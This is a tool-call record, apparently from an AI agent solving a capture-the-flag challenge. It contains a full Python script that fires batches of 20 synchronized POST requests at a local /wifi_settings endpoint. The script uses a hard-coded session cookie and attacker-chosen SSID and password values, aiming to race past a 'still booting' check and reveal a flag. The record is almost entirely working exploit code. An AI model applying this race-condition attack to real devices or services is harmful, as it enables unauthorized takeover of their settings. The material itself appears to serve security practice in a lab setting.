# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"并发 20 个 wifi_settings POST 竞态绕过 booting 检查","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport socket, threading, re\nHOST, PORT = \"127.0.0.1\", 32881\n\ndef recv_all(s, wait=0.6):\n    s.settimeout(wait)\n    data = b\"\"\n    try:\n        while True:\n            d = s.recv(65536)\n            if not d: break\n            data += d\n    except socket.timeout: pass\n    return data\n\ntok = \"4DcbaV8oziQ7-oTWqTX_PTu1uY--RCxoUTGYvIYNu8M\"\nresults = []\nlock = threading.Lock()\n\nfor rnd in range(1, 8):\n    results.clear()\n    barrier = threading.Barrier(20)\n    def do_post(i):\n        barrier.wait()\n        body = \"ssid= attacker\u0026password=pwned\u0026security=None\"\n        body = \"ssid=attacker\u0026password=pwned\u0026security=None\"\n        s = socket.create_connection((HOST, PORT), timeout=10)\n        h = f\"POST /wifi_settings HTTP/1.1\\r\\nHost: 127.0.0.1:32881\\r\\nCookie: session={tok}\\r\\nContent-Type: application/x-www-form-urlencoded\\r\\nContent-Length: {len(body)}\\r\\n\\r\\n{body}\"\n        s.sendall(h.encode())\n        d = recv_all(s)\n        s.close()\n        with lock: results.append(d)\n    ts = [threading.Thread(target=do_post, args=(i,)) for i in range(20)]\n    for t in ts: t.start()\n    for t in ts: t.join()\n    booting = sum(1 for r in results if b\"still booting\" in r)\n    ok = sum(1 for r in results if b\"302\" in r.split(b\"\\r\\n\")[0])\n    flag = any(b\"flag{\" in r.lower() for r in results)\n    other = 20 - booting - ok\n    print(f\"round {rnd}: booting={booting} redirect={ok} other={other} flag={flag}\")\n    if flag:\n        for r in results:\n            if b\"flag{\" in r.lower():\n                print(r.decode(\"utf-8\",\"replace\")[:2000])\n                break\n        break\nEOF"},"identifier":"wifi_race_post"}
```

